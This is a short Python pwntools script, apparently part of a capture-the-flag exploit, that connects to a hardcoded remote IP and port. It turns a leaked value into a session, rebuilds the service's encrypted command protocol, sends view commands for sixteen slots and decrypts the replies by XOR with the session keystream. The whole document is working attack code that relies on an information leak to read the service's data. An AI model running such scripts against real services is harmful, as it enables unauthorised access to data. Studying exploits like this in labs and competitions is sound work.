#!/usr/bin/env python3
import struct
import sys
from pwn import *
from exploit import CMD_VIEW, Session, recv_leak


def main(target='47.128.14.16:1342'):
    host, port = target.split(':')
    p = remote(host, int(port))
    leak16 = recv_leak(p)
    sess = Session(leak16)

    def send_cmd(cmd, word=0, payload=b''):
        hdr = sess.cmd_header(cmd, word)
        enc = sess.encrypt(payload)
        sess.next()
        p.send(hdr + enc)

    results = {}
    for i in range(16):
        send_cmd(CMD_VIEW, 0, bytes([i]))
        try:
            data = p.recv(timeout=0.5)
        except Exception:
            data = b''
        # decrypt using the session keystream for the last command
        if data:
            sess.count -= 1
            ks = sess.stream(len(data))
            sess.count += 1
            dec = bytes(a ^ b for a, b in zip(data, ks))
        else:
            dec = b''
        results[i] = dec
    p.close()
    for i, d in results.items():
        print(f"slot {i}: {d}")

if __name__ == '__main__':
    main(sys.argv[1] if len(sys.argv)>1 else '47.128.14.16:1342')
